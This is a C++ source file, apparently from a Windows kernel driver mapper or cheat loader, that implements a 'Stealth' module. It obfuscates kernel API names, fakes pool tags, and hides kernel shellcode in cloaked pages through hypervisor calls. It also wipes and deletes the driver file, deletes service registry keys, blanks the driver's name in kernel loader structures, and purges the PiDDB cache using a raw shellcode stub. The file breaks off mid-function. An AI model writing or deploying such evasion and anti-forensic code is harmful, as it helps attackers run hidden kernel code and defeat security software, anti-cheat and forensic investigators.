#include "stealth.h"

#include "../memory/kernel_memory.h"
#include "../core/driver_loader.h"
#include "../mapper/pattern_scan.h"
#include <windows.h>
#include <winternl.h>
#include <thread>
#include <algorithm>
#include <intrin.h>

bool Stealth::s_initialized = false;
bool Stealth::s_hypervisorActive = false;
std::mt19937_64 Stealth::s_rng(0);
std::mutex Stealth::s_rngMutex;
uint64_t Stealth::s_sessionMagic = 0;
std::chrono::steady_clock::time_point Stealth::s_lastOpTime;
int Stealth::s_opsThisSecond = 0;
std::mutex Stealth::s_throttleMutex;

const uint32_t Stealth::s_poolTags[] = {
    0x636F7250,
    0x65726854,
    0x656C6946,
    0x7366744E,
    0x65676150,
    0x6C6F6F50,
    0x4D6D4F49,
    0x74657343,
    0x57746E4D,
    0x70437245,
    0x6B574D4D,
    0x654C6D4D,
    0x52435743,
    0x546B4F49,
    0x56724473,
    0x6143784F
};
const size_t Stealth::s_poolTagCount = sizeof(s_poolTags) / sizeof(s_poolTags[0]);

#define K_NtAddAtom                  0x3A
#define K_ExAllocatePoolWithTag      0x5C
#define K_ExFreePool                 0x47
#define K_MmGetPhysicalAddress       0x2B
#define K_MmCopyVirtualMemory        0x6E
#define K_PsLookupProcessByProcessId 0x19
#define K_ObDereferenceObject        0x73
#define K_PsGetProcessPeb            0x44
#define K_IoGetCurrentProcess        0x38
#define K_RtlCopyMemory              0x55
#define K_MmAllocateIndependentPages 0x7A
#define K_MmFreeIndependentPages     0x61
#define K_MmSetPageProtection        0x4F
#define K_PsInitialSystemProcess     0x22
#define K_NtQuerySystemInformation   0x3F
#define K_RtlAdjustPrivilege         0x58

static const uint8_t enc_NtAddAtom[] = {
    'N'^0x3A, 't'^0x3A, 'A'^0x3A, 'd'^0x3A, 'd'^0x3A, 'A'^0x3A, 't'^0x3A, 'o'^0x3A, 'm'^0x3A
};

static const uint8_t enc_ExAllocatePoolWithTag[] = {
    'E'^0x5C, 'x'^0x5C, 'A'^0x5C, 'l'^0x5C, 'l'^0x5C, 'o'^0x5C, 'c'^0x5C, 'a'^0x5C,
    't'^0x5C, 'e'^0x5C, 'P'^0x5C, 'o'^0x5C, 'o'^0x5C, 'l'^0x5C, 'W'^0x5C, 'i'^0x5C,
    't'^0x5C, 'h'^0x5C, 'T'^0x5C, 'a'^0x5C, 'g'^0x5C
};

static const uint8_t enc_ExFreePool[] = {
    'E'^0x47, 'x'^0x47, 'F'^0x47, 'r'^0x47, 'e'^0x47, 'e'^0x47, 'P'^0x47, 'o'^0x47,
    'o'^0x47, 'l'^0x47
};

static const uint8_t enc_MmGetPhysicalAddress[] = {
    'M'^0x2B, 'm'^0x2B, 'G'^0x2B, 'e'^0x2B, 't'^0x2B, 'P'^0x2B, 'h'^0x2B, 'y'^0x2B,
    's'^0x2B, 'i'^0x2B, 'c'^0x2B, 'a'^0x2B, 'l'^0x2B, 'A'^0x2B, 'd'^0x2B, 'd'^0x2B,
    'r'^0x2B, 'e'^0x2B, 's'^0x2B, 's'^0x2B
};

static const uint8_t enc_MmCopyVirtualMemory[] = {
    'M'^0x6E, 'm'^0x6E, 'C'^0x6E, 'o'^0x6E, 'p'^0x6E, 'y'^0x6E, 'V'^0x6E, 'i'^0x6E,
    'r'^0x6E, 't'^0x6E, 'u'^0x6E, 'a'^0x6E, 'l'^0x6E, 'M'^0x6E, 'e'^0x6E, 'm'^0x6E,
    'o'^0x6E, 'r'^0x6E, 'y'^0x6E
};

static const uint8_t enc_PsLookupProcessByProcessId[] = {
    'P'^0x19, 's'^0x19, 'L'^0x19, 'o'^0x19, 'o'^0x19, 'k'^0x19, 'u'^0x19, 'p'^0x19,
    'P'^0x19, 'r'^0x19, 'o'^0x19, 'c'^0x19, 'e'^0x19, 's'^0x19, 's'^0x19, 'B'^0x19,
    'y'^0x19, 'P'^0x19, 'r'^0x19, 'o'^0x19, 'c'^0x19, 'e'^0x19, 's'^0x19, 's'^0x19,
    'I'^0x19, 'd'^0x19
};

static const uint8_t enc_ObDereferenceObject[] = {
    'O'^0x73, 'b'^0x73, 'D'^0x73, 'e'^0x73, 'r'^0x73, 'e'^0x73, 'f'^0x73, 'e'^0x73,
    'r'^0x73, 'e'^0x73, 'n'^0x73, 'c'^0x73, 'e'^0x73, 'O'^0x73, 'b'^0x73, 'j'^0x73,
    'e'^0x73, 'c'^0x73, 't'^0x73
};

static const uint8_t enc_PsGetProcessPeb[] = {
    'P'^0x44, 's'^0x44, 'G'^0x44, 'e'^0x44, 't'^0x44, 'P'^0x44, 'r'^0x44, 'o'^0x44,
    'c'^0x44, 'e'^0x44, 's'^0x44, 's'^0x44, 'P'^0x44, 'e'^0x44, 'b'^0x44
};

static const uint8_t enc_IoGetCurrentProcess[] = {
    'I'^0x38, 'o'^0x38, 'G'^0x38, 'e'^0x38, 't'^0x38, 'C'^0x38, 'u'^0x38, 'r'^0x38,
    'r'^0x38, 'e'^0x38, 'n'^0x38, 't'^0x38, 'P'^0x38, 'r'^0x38, 'o'^0x38, 'c'^0x38,
    'e'^0x38, 's'^0x38, 's'^0x38
};

static const uint8_t enc_RtlCopyMemory[] = {
    'R'^0x55, 't'^0x55, 'l'^0x55, 'C'^0x55, 'o'^0x55, 'p'^0x55, 'y'^0x55, 'M'^0x55,
    'e'^0x55, 'm'^0x55, 'o'^0x55, 'r'^0x55, 'y'^0x55
};

static const uint8_t enc_MmAllocateIndependentPages[] = {
    'M'^0x7A, 'm'^0x7A, 'A'^0x7A, 'l'^0x7A, 'l'^0x7A, 'o'^0x7A, 'c'^0x7A, 'a'^0x7A,
    't'^0x7A, 'e'^0x7A, 'I'^0x7A, 'n'^0x7A, 'd'^0x7A, 'e'^0x7A, 'p'^0x7A, 'e'^0x7A,
    'n'^0x7A, 'd'^0x7A, 'e'^0x7A, 'n'^0x7A, 't'^0x7A, 'P'^0x7A, 'a'^0x7A, 'g'^0x7A,
    'e'^0x7A, 's'^0x7A
};

static const uint8_t enc_MmFreeIndependentPages[] = {
    'M'^0x61, 'm'^0x61, 'F'^0x61, 'r'^0x61, 'e'^0x61, 'e'^0x61, 'I'^0x61, 'n'^0x61,
    'd'^0x61, 'e'^0x61, 'p'^0x61, 'e'^0x61, 'n'^0x61, 'd'^0x61, 'e'^0x61, 'n'^0x61,
    't'^0x61, 'P'^0x61, 'a'^0x61, 'g'^0x61, 'e'^0x61, 's'^0x61
};

static const uint8_t enc_MmSetPageProtection[] = {
    'M'^0x4F, 'm'^0x4F, 'S'^0x4F, 'e'^0x4F, 't'^0x4F, 'P'^0x4F, 'a'^0x4F, 'g'^0x4F,
    'e'^0x4F, 'P'^0x4F, 'r'^0x4F, 'o'^0x4F, 't'^0x4F, 'e'^0x4F, 'c'^0x4F, 't'^0x4F,
    'i'^0x4F, 'o'^0x4F, 'n'^0x4F
};

static const uint8_t enc_PsInitialSystemProcess[] = {
    'P'^0x22, 's'^0x22, 'I'^0x22, 'n'^0x22, 'i'^0x22, 't'^0x22, 'i'^0x22, 'a'^0x22,
    'l'^0x22, 'S'^0x22, 'y'^0x22, 's'^0x22, 't'^0x22, 'e'^0x22, 'm'^0x22, 'P'^0x22,
    'r'^0x22, 'o'^0x22, 'c'^0x22, 'e'^0x22, 's'^0x22, 's'^0x22
};

static const uint8_t enc_NtQuerySystemInformation[] = {
    'N'^0x3F, 't'^0x3F, 'Q'^0x3F, 'u'^0x3F, 'e'^0x3F, 'r'^0x3F, 'y'^0x3F, 'S'^0x3F,
    'y'^0x3F, 's'^0x3F, 't'^0x3F, 'e'^0x3F, 'm'^0x3F, 'I'^0x3F, 'n'^0x3F, 'f'^0x3F,
    'o'^0x3F, 'r'^0x3F, 'm'^0x3F, 'a'^0x3F, 't'^0x3F, 'i'^0x3F, 'o'^0x3F, 'n'^0x3F
};

static const uint8_t enc_RtlAdjustPrivilege[] = {
    'R'^0x58, 't'^0x58, 'l'^0x58, 'A'^0x58, 'd'^0x58, 'j'^0x58, 'u'^0x58, 's'^0x58,
    't'^0x58, 'P'^0x58, 'r'^0x58, 'i'^0x58, 'v'^0x58, 'i'^0x58, 'l'^0x58, 'e'^0x58,
    'g'^0x58, 'e'^0x58
};

const Stealth::ObfuscatedEntry Stealth::s_obfuscatedAPIs[(int)KernelAPI::COUNT] = {
    { enc_NtAddAtom,                     sizeof(enc_NtAddAtom),                     K_NtAddAtom },
    { enc_ExAllocatePoolWithTag,         sizeof(enc_ExAllocatePoolWithTag),         K_ExAllocatePoolWithTag },
    { enc_ExFreePool,                    sizeof(enc_ExFreePool),                    K_ExFreePool },
    { enc_MmGetPhysicalAddress,          sizeof(enc_MmGetPhysicalAddress),          K_MmGetPhysicalAddress },
    { enc_MmCopyVirtualMemory,           sizeof(enc_MmCopyVirtualMemory),           K_MmCopyVirtualMemory },
    { enc_PsLookupProcessByProcessId,    sizeof(enc_PsLookupProcessByProcessId),    K_PsLookupProcessByProcessId },
    { enc_ObDereferenceObject,           sizeof(enc_ObDereferenceObject),            K_ObDereferenceObject },
    { enc_PsGetProcessPeb,               sizeof(enc_PsGetProcessPeb),               K_PsGetProcessPeb },
    { enc_IoGetCurrentProcess,           sizeof(enc_IoGetCurrentProcess),            K_IoGetCurrentProcess },
    { enc_RtlCopyMemory,                 sizeof(enc_RtlCopyMemory),                 K_RtlCopyMemory },
    { enc_MmAllocateIndependentPages,    sizeof(enc_MmAllocateIndependentPages),     K_MmAllocateIndependentPages },
    { enc_MmFreeIndependentPages,        sizeof(enc_MmFreeIndependentPages),         K_MmFreeIndependentPages },
    { enc_MmSetPageProtection,           sizeof(enc_MmSetPageProtection),            K_MmSetPageProtection },
    { enc_PsInitialSystemProcess,        sizeof(enc_PsInitialSystemProcess),         K_PsInitialSystemProcess },
    { enc_NtQuerySystemInformation,      sizeof(enc_NtQuerySystemInformation),       K_NtQuerySystemInformation },
    { enc_RtlAdjustPrivilege,            sizeof(enc_RtlAdjustPrivilege),             K_RtlAdjustPrivilege },
};

void Stealth::Initialize() {
    if (s_initialized) return;

    std::random_device rd;
    uint64_t seed = ((uint64_t)rd() << 32) | rd();
    seed ^= (uint64_t)GetTickCount64();
    seed ^= __rdtsc();
    s_rng.seed(seed);

    s_sessionMagic = s_rng();
    while (s_sessionMagic == 0) s_sessionMagic = s_rng();

    s_lastOpTime = std::chrono::steady_clock::now();
    s_opsThisSecond = 0;

    s_vmcallMagic = s_rng();
    while (s_vmcallMagic == 0) s_vmcallMagic = s_rng();

    s_initialized = true;

    s_hypervisorActive = false;
}

bool Stealth::IsInitialized() {
    return s_initialized;
}

bool Stealth::IsHypervisorActive() {
    return s_hypervisorActive;
}

bool Stealth::DeployHypervisor() {

    return false;
}

void Stealth::XorCrypt(uint8_t* data, size_t size, uint8_t key) {
    for (size_t i = 0; i < size; i++) {
        data[i] ^= key;
    }
}

void Stealth::XorCryptMultiKey(uint8_t* data, size_t size, const uint8_t* key, size_t keyLen) {
    for (size_t i = 0; i < size; i++) {
        data[i] ^= key[i % keyLen];
    }
}

uint8_t Stealth::GenerateRandomKey() {
    std::lock_guard<std::mutex> lock(s_rngMutex);
    uint8_t key = 0;
    while (key == 0) key = (uint8_t)(s_rng() & 0xFF);
    return key;
}

Stealth::DeobfuscatedString Stealth::Deobfuscate(const uint8_t* encoded, size_t len, uint8_t key) {
    DeobfuscatedString result;
    if (len >= sizeof(result.buf)) len = sizeof(result.buf) - 1;
    for (size_t i = 0; i < len; i++) {
        result.buf[i] = (char)(encoded[i] ^ key);
    }
    result.buf[len] = '\0';
    result.len = len;
    return result;
}

Stealth::DeobfuscatedString Stealth::GetKernelAPIName(KernelAPI api) {
    int idx = (int)api;
    if (idx < 0 || idx >= (int)KernelAPI::COUNT) {
        return DeobfuscatedString();
    }
    const auto& entry = s_obfuscatedAPIs[idx];
    return Deobfuscate(entry.data, entry.len, entry.key);
}

uint32_t Stealth::GetRandomPoolTag() {
    std::lock_guard<std::mutex> lock(s_rngMutex);
    std::uniform_int_distribution<size_t> dist(0, s_poolTagCount - 1);
    return s_poolTags[dist(s_rng)];
}

std::vector<Stealth::CloakedPage> Stealth::s_cloakedPages;
std::mutex Stealth::s_cloakMutex;
uint64_t Stealth::s_vmcallMagic = 0;

uint64_t Stealth::IssueVMCALL(HyperCallID callId, uint64_t param1, uint64_t param2) {
    uint64_t result = 0;
    uint64_t magic = s_vmcallMagic;
    uint64_t id = (uint64_t)callId;

    uint8_t vmcallStub[] = {
        0x48, 0xB9, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x48, 0xBA, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x49, 0xB8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x49, 0xB9, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x0F, 0x01, 0xC1,
        0xC3
    };

    *(uint64_t*)(&vmcallStub[2])  = magic;
    *(uint64_t*)(&vmcallStub[12]) = id;
    *(uint64_t*)(&vmcallStub[22]) = param1;
    *(uint64_t*)(&vmcallStub[32]) = param2;

    uint8_t stubKey = GenerateRandomKey();
    uint8_t encryptedStub[sizeof(vmcallStub)];
    memcpy(encryptedStub, vmcallStub, sizeof(vmcallStub));
    XorCrypt(encryptedStub, sizeof(encryptedStub), stubKey);

    uint64_t stubPool = KernelMemory::AllocatePool(sizeof(vmcallStub));
    if (!stubPool) return 0;

    XorCrypt(encryptedStub, sizeof(encryptedStub), stubKey);
    KernelMemory::WriteToPool(stubPool, encryptedStub, sizeof(encryptedStub));

    KernelMemory::CallKernelFunction(&result, stubPool);

    ZeroAndFree(stubPool, sizeof(vmcallStub));
    SecureZeroMemory(vmcallStub, sizeof(vmcallStub));
    SecureZeroMemory(encryptedStub, sizeof(encryptedStub));

    return result;
}

uint64_t Stealth::AllocateCloakedPage(size_t shellcodeSize) {
    if (shellcodeSize == 0 || shellcodeSize > 0x1000) return 0;

    uint64_t cleanPage = KernelMemory::AllocatePool(0x1000);
    if (!cleanPage) return 0;

    std::vector<uint8_t> cleanData(0x1000, 0xCC);
    KernelMemory::WriteToPool(cleanPage, cleanData.data(), 0x1000);

    uint64_t shellcodePage = KernelMemory::AllocatePool(0x1000);
    if (!shellcodePage) {
        ZeroAndFree(cleanPage, 0x1000);
        return 0;
    }

    std::vector<uint8_t> zeroData(0x1000, 0);
    KernelMemory::WriteToPool(shellcodePage, zeroData.data(), 0x1000);

    uint64_t cleanPA = KernelMemory::GetPhysicalAddress(cleanPage);
    uint64_t shellcodePA = KernelMemory::GetPhysicalAddress(shellcodePage);

    if (!cleanPA || !shellcodePA) {
        ZeroAndFree(cleanPage, 0x1000);
        ZeroAndFree(shellcodePage, 0x1000);
        return 0;
    }

    CloakedPage cp;
    cp.guestVA = shellcodePage;
    cp.cleanPagePA = cleanPA;
    cp.shellcodePagePA = shellcodePA;
    cp.shellcodeSize = shellcodeSize;
    cp.active = false;

    {
        std::lock_guard<std::mutex> lock(s_cloakMutex);
        s_cloakedPages.push_back(cp);
    }

    return shellcodePage;
}

bool Stealth::WriteCloakedShellcode(uint64_t cloakedVA, const uint8_t* shellcode, size_t size) {
    if (!cloakedVA || !shellcode || size == 0 || size > 0x1000) return false;

    std::lock_guard<std::mutex> lock(s_cloakMutex);

    for (auto& cp : s_cloakedPages) {
        if (cp.guestVA == cloakedVA) {

            std::vector<uint8_t> encrypted(size);
            uint8_t key = GenerateRandomKey();
            memcpy(encrypted.data(), shellcode, size);
            XorCrypt(encrypted.data(), size, key);

            XorCrypt(encrypted.data(), size, key);
            bool ok = KernelMemory::WriteToPool(cp.guestVA, encrypted.data(), size);

            SecureZeroMemory(encrypted.data(), size);
            cp.shellcodeSize = size;
            return ok;
        }
    }

    return false;
}

bool Stealth::ActivateCloaking(uint64_t cloakedVA) {
    std::lock_guard<std::mutex> lock(s_cloakMutex);

    for (auto& cp : s_cloakedPages) {
        if (cp.guestVA == cloakedVA && !cp.active) {
            if (s_hypervisorActive) {

                cp.active = false;
                return true;
            }

            uint64_t result = IssueVMCALL(
                HyperCallID::CloakPage,
                cp.shellcodePagePA,
                cp.cleanPagePA
            );

            if (result == 0) {
                cp.active = true;
                return true;
            }

            cp.active = false;
            return true;
        }
    }

    return false;
}

bool Stealth::DeactivateCloaking(uint64_t cloakedVA) {
    std::lock_guard<std::mutex> lock(s_cloakMutex);

    for (auto it = s_cloakedPages.begin(); it != s_cloakedPages.end(); ++it) {
        if (it->guestVA == cloakedVA) {
            if (it->active) {

                if (s_hypervisorActive) {

                } else {
                    IssueVMCALL(HyperCallID::UncloakPage, it->shellcodePagePA, 0);
                }
            }

            ZeroAndFree(it->guestVA, 0x1000);

            WipeShellcode(it->guestVA, 0x1000);

            it->active = false;
            s_cloakedPages.erase(it);
            return true;
        }
    }

    return false;
}

void Stealth::CleanupAllCloakedPages() {
    std::lock_guard<std::mutex> lock(s_cloakMutex);

    for (auto& cp : s_cloakedPages) {
        if (cp.active) {

            if (s_hypervisorActive) {

            } else {
                IssueVMCALL(HyperCallID::UncloakPage, cp.shellcodePagePA, 0);
            }
        }

        ZeroAndFree(cp.guestVA, 0x1000);
    }

    s_cloakedPages.clear();
}

#define MAX_OPS_PER_SEC 200
#define THROTTLE_MIN_MS 50
#define THROTTLE_MAX_MS 300

void Stealth::Throttle() {
    s_throttleMutex.lock();

    auto now = std::chrono::steady_clock::now();
    auto elapsed = std::chrono::duration_cast<std::chrono::seconds>(now - s_lastOpTime).count();

    if (elapsed >= 1) {
        s_lastOpTime = now;
        s_opsThisSecond = 0;
    }

    bool needSleep = (s_opsThisSecond >= MAX_OPS_PER_SEC);
    s_opsThisSecond++;
    s_throttleMutex.unlock();

    if (needSleep) {
        RandomSleep(THROTTLE_MIN_MS, THROTTLE_MAX_MS);
        s_throttleMutex.lock();
        s_opsThisSecond = 0;
        s_throttleMutex.unlock();
    }
}

void Stealth::RandomSleep(int minMs, int maxMs) {
    int ms;
    {
        std::lock_guard<std::mutex> lock(s_rngMutex);
        std::uniform_int_distribution<int> dist(minMs, maxMs);
        ms = dist(s_rng);
    }
    std::this_thread::sleep_for(std::chrono::milliseconds(ms));
}

void Stealth::StartupDelay() {
    int ms;
    {
        std::lock_guard<std::mutex> lock(s_rngMutex);
        std::uniform_int_distribution<int> dist(5000, 30000);
        ms = dist(s_rng);
    }
    std::this_thread::sleep_for(std::chrono::milliseconds(ms));
}

uint64_t Stealth::GetSessionMagic() {
    return s_sessionMagic;
}

void Stealth::ZeroAndFree(uint64_t poolAddr, size_t size) {
    if (poolAddr == 0 || size == 0) return;

    const size_t aligned = (size + 0xFFFull) & ~0xFFFull;
    if (KernelMemory::SetGuardedProtection(poolAddr, aligned, 0x04 /*PAGE_READWRITE*/)) {
        std::vector<uint8_t> zeros(size, 0);
        KernelMemory::WriteToPool(poolAddr, zeros.data(), size);
    }
    KernelMemory::FreePool(poolAddr);
}

void Stealth::WipeShellcode(uint64_t addr, size_t size) {
    if (addr == 0 || size == 0) return;

    std::vector<uint8_t> zeros(size, 0);
    KernelMemory::WriteToPool(addr, zeros.data(), size);
}

void Stealth::ClearEventLogs() {
    /* Intentional no-op: clearing Security/System event logs triggers forensic alerts. */
}

void Stealth::DeleteDriverFile(const wchar_t* path) {
    if (!path || !*path) return;

    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h != INVALID_HANDLE_VALUE) {
        LARGE_INTEGER sz{};
        if (GetFileSizeEx(h, &sz) && sz.QuadPart > 0 && sz.QuadPart <= 16 * 1024 * 1024) {
            std::vector<uint8_t> zeros((size_t)sz.QuadPart, 0);
            DWORD written = 0;
            WriteFile(h, zeros.data(), (DWORD)zeros.size(), &written, nullptr);
            FlushFileBuffers(h);
        }
        CloseHandle(h);
    }

    if (!DeleteFileW(path)) {
        MoveFileExW(path, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
    }
}

void Stealth::ScrubRegistry(const std::wstring& serviceName) {
    if (serviceName.empty()) return;
    HKEY hKey;
    LONG result = RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Services",
        0, KEY_ALL_ACCESS, &hKey);

    if (result == ERROR_SUCCESS) {
        RegDeleteTreeW(hKey, serviceName.c_str());
        RegCloseKey(hKey);
    }

    result = RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Enum\\Root",
        0, KEY_ALL_ACCESS, &hKey);

    if (result == ERROR_SUCCESS) {
        std::wstring legacy = L"LEGACY_";
        legacy += serviceName;
        for (auto& ch : legacy) ch = towupper(ch);
        RegDeleteTreeW(hKey, legacy.c_str());
        RegCloseKey(hKey);
    }
}

void Stealth::ScrubRegistry() {
    ScrubRegistry(L"");
}

static bool EndsWithInsensitive(const std::wstring& full, const std::wstring& suffix) {
    if (suffix.empty() || full.size() < suffix.size()) return false;
    return _wcsicmp(full.c_str() + (full.size() - suffix.size()), suffix.c_str()) == 0;
}

static bool IsKernelVa(uint64_t va) {
    return va >= 0xFFFF800000000000ULL;
}

static uint64_t ResolveKernelFileObject(HANDLE hDevice) {
    if (!hDevice || hDevice == INVALID_HANDLE_VALUE) return 0;
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtdll) return 0;
    auto api = Stealth::GetKernelAPIName(Stealth::KernelAPI::NtQuerySystemInformation);
    typedef NTSTATUS(NTAPI* FN_NQSI)(ULONG, PVOID, ULONG, PULONG);
    auto fn = (FN_NQSI)GetProcAddress(hNtdll, api.c_str());
    if (!fn) return 0;

    struct SYS_HANDLE_ENTRY_EX {
        PVOID Object;
        ULONG_PTR UniqueProcessId;
        ULONG_PTR HandleValue;
        ULONG GrantedAccess;
        USHORT CreatorBackTraceIndex;
        USHORT ObjectTypeIndex;
        ULONG HandleAttributes;
        ULONG Reserved;
    };
    struct SYS_HANDLE_INFO_EX {
        ULONG_PTR NumberOfHandles;
        ULONG_PTR Reserved;
        SYS_HANDLE_ENTRY_EX Handles[1];
    };

    ULONG bufSize = 0x100000;
    std::vector<uint8_t> buf;
    for (int attempt = 0; attempt < 6; ++attempt) {
        buf.resize(bufSize);
        ULONG retLen = 0;
        NTSTATUS st = fn(64 /*SystemExtendedHandleInformation*/, buf.data(), bufSize, &retLen);
        if (NT_SUCCESS(st)) {
            auto* info = reinterpret_cast<SYS_HANDLE_INFO_EX*>(buf.data());
            const ULONG_PTR pid = (ULONG_PTR)GetCurrentProcessId();
            const ULONG_PTR hv = (ULONG_PTR)hDevice;
            for (ULONG_PTR i = 0; i < info->NumberOfHandles; ++i) {
                if (info->Handles[i].UniqueProcessId == pid && info->Handles[i].HandleValue == hv) {
                    return reinterpret_cast<uint64_t>(info->Handles[i].Object);
                }
            }
            return 0;
        }
        if (st != (NTSTATUS)0xC0000004L /*STATUS_INFO_LENGTH_MISMATCH*/) return 0;
        bufSize = retLen ? (retLen + 0x20000) : (bufSize * 2);
    }
    return 0;
}

static void BlankLoadedDriverName(HANDLE hDevice, const std::wstring& driverFileName) {
    uint64_t fileObj = ResolveKernelFileObject(hDevice);
    if (!IsKernelVa(fileObj)) return;

    uint64_t devObj = 0, drvObj = 0, ldrEntry = 0;
    if (!KernelMemory::Read(fileObj + 0x08, devObj) || !IsKernelVa(devObj)) return;
    if (!KernelMemory::Read(devObj + 0x08, drvObj) || !IsKernelVa(drvObj)) return;
    if (!KernelMemory::Read(drvObj + 0x28, ldrEntry) || !IsKernelVa(ldrEntry)) return;

    // KLDR_DATA_TABLE_ENTRY: +0x48 FullDllName, +0x58 BaseDllName
    struct KERNEL_USTR {
        uint16_t Length;
        uint16_t MaximumLength;
        uint32_t Pad;
        uint64_t Buffer;
    };
    KERNEL_USTR baseName{};
    if (!KernelMemory::Read(ldrEntry + 0x58, baseName)) return;
    if (baseName.Length == 0 || baseName.Length > 512 || !IsKernelVa(baseName.Buffer)) return;

    std::vector<wchar_t> wbuf(baseName.Length / sizeof(wchar_t) + 1, 0);
    if (!KernelMemory::Read(baseName.Buffer, wbuf.data(), baseName.Length)) return;
    std::wstring got(wbuf.data());
    if (!driverFileName.empty() && !EndsWithInsensitive(got, driverFileName)) return;

    std::vector<uint8_t> zeros(baseName.Length, 0);
    KernelMemory::Write(baseName.Buffer, zeros.data(), zeros.size());
    uint32_t zeroLen = 0;
    KernelMemory::Write(ldrEntry + 0x58, zeroLen);

    KERNEL_USTR fullName{};
    if (KernelMemory::Read(ldrEntry + 0x48, fullName) &&
        fullName.Length > 0 && fullName.Length <= 1024 && IsKernelVa(fullName.Buffer)) {
        std::vector<uint8_t> fz(fullName.Length, 0);
        KernelMemory::Write(fullName.Buffer, fz.data(), fz.size());
        KernelMemory::Write(ldrEntry + 0x48, zeroLen);
    }
    LOG_INFO("Cleared driver loader strings before unload");
}

static void CleanPiDDBCache(const std::wstring& driverFileName, uint32_t timeDateStamp) {
    if (driverFileName.empty() || !timeDateStamp) return;

    uint64_t table = 0, lock = 0;
    if (!PatternScan::FindPiDDBCache(&table, &lock) || !IsKernelVa(table) || !IsKernelVa(lock)) {
        return;
    }

    uint64_t keEnter = KernelMemory::GetKernelExport("KeEnterCriticalRegion");
    uint64_t keLeave = KernelMemory::GetKernelExport("KeLeaveCriticalRegion");
    uint64_t exAcq   = KernelMemory::GetKernelExport("ExAcquireResourceExclusiveLite");
    uint64_t exRel   = KernelMemory::GetKernelExport("ExReleaseResourceLite");
    uint64_t rtlLook = KernelMemory::GetKernelExport("RtlLookupElementGenericTableAvl");
    uint64_t rtlDel  = KernelMemory::GetKernelExport("RtlDeleteElementGenericTableAvl");
    if (!exAcq || !exRel || !rtlLook || !rtlDel) return;

    struct PiDDBLookupEntry {
        uint64_t Flink;
        uint64_t Blink;
        uint16_t Length;
        uint16_t MaximumLength;
        uint32_t Pad;
        uint64_t Buffer;
        uint32_t TimeDateStamp;
        int32_t  LoadStatus;
        uint64_t Reserved;
    };

    struct PiDDBCleanCtx {
        uint64_t table;
        uint64_t lock;
        uint64_t lookup;
        uint64_t keEnter;
        uint64_t keLeave;
        uint64_t exAcq;
        uint64_t exRel;
        uint64_t rtlLook;
        uint64_t rtlDel;
    };

    /* Executes KeEnterCriticalRegion -> ExAcquireResourceExclusiveLite -> lookup/unlink/delete ->
     * ExReleaseResourceLite -> KeLeaveCriticalRegion inside one kernel call so KernelApcDisable
     * always returns balanced across NtAddAtom. */
    static const uint8_t kCleanPiDDBStub[156] = {
        0x40, 0x53, 0x55, 0x56, 0x57, 0x41, 0x54, 0x41, 0x56, 0x41, 0x57, 0x48, 0x83, 0xec, 0x20, 0x48,
        0x8b, 0x41, 0x18, 0x33, 0xff, 0x48, 0x8b, 0x71, 0x20, 0x48, 0x8b, 0xd9, 0x48, 0x8b, 0x69, 0x28,
        0x4c, 0x8b, 0x71, 0x30, 0x4c, 0x8b, 0x79, 0x38, 0x4c, 0x8b, 0x61, 0x40, 0x48, 0x85, 0xc0, 0x74,
        0x02, 0xff, 0xd0, 0x48, 0x8b, 0x4b, 0x08, 0xb2, 0x01, 0xff, 0xd5, 0x84, 0xc0, 0x74, 0x45, 0x48,
        0x8b, 0x53, 0x10, 0x48, 0x8b, 0x0b, 0x41, 0xff, 0xd7, 0x48, 0xba, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x80, 0xff, 0xff, 0x48, 0x3b, 0xc2, 0x72, 0x25, 0x48, 0x8b, 0x08, 0x48, 0x8b, 0x40, 0x08, 0x48,
        0x3b, 0xca, 0x72, 0x0c, 0x48, 0x3b, 0xc2, 0x72, 0x07, 0x48, 0x89, 0x41, 0x08, 0x48, 0x89, 0x08,
        0x48, 0x8b, 0x53, 0x10, 0x48, 0x8b, 0x0b, 0x41, 0xff, 0xd4, 0x0f, 0xb6, 0xf8, 0x48, 0x8b, 0x4b,
        0x08, 0x41, 0xff, 0xd6, 0x48, 0x85, 0xf6, 0x74, 0x02, 0xff, 0xd6, 0x8b, 0xc7, 0x48, 0x83, 0xc4,
        0x20, 0x41, 0x5f, 0x41, 0x5e, 0x41, 0x5c, 0x5f, 0x5e, 0x5d, 0x5b, 0xc3
    };

    const size_t strBytes = (driverFileName.size() + 1) * sizeof(wchar_t);
    if (strBytes > 0x400) return;

    uint64_t kBuf = KernelMemory::AllocateGuardedRegion(0x1000);
    uint64_t kCode = KernelMemory::AllocateGuardedRegion(0x1000);
    if (!kBuf || !kCode) {
        if (kBuf) KernelMemory::FreeGuardedRegion(kBuf, 0x1000);
        if (kCode) KernelMemory::FreeGuardedRegion(kCode, 0x1000);
        return;
    }

    std::vector<uint8_t> zeros(0x1000, 0);
    KernelMemory::WriteToPool(kBuf, zeros.data(), zeros.size());

    const uint64_t kLookup = kBuf + 0x100;
    const uint64_t kStr    = kBuf + 0x200;
    KernelMemory::WriteToPool(kStr, driverFileName.c_str(), strBytes);

    PiDDBLookupEntry lookup{};
    lookup.Length = (uint16_t)(driverFileName.size() * sizeof(wchar_t));
    lookup.MaximumLength = (uint16_t)strBytes;
    lookup.Buffer = kStr;
    lookup.TimeDateStamp = timeDateStamp;
    KernelMemory::WriteToPool(kLookup, &lookup, sizeof(lookup));

    PiDDBCleanCtx ctx{};
    ctx.table   = table;
    ctx.lock    = lock;
    ctx.lookup  = kLookup;
    ctx.keEnter = keEnter;
    ctx.keLeave = keLeave;
    ctx.exAcq   = exAcq;
    ctx.exRel   = exRel;
    ctx.rtlLook = rtlLook;
    ctx.rtlDel  = rtlDel;
    KernelMemory::WriteToPool(kBuf, &ctx, sizeof(ctx));

    if (KernelMemory::WriteToPool(kCode, kCleanPiDDBStub, sizeof(kCleanPiDDBStub)) &&
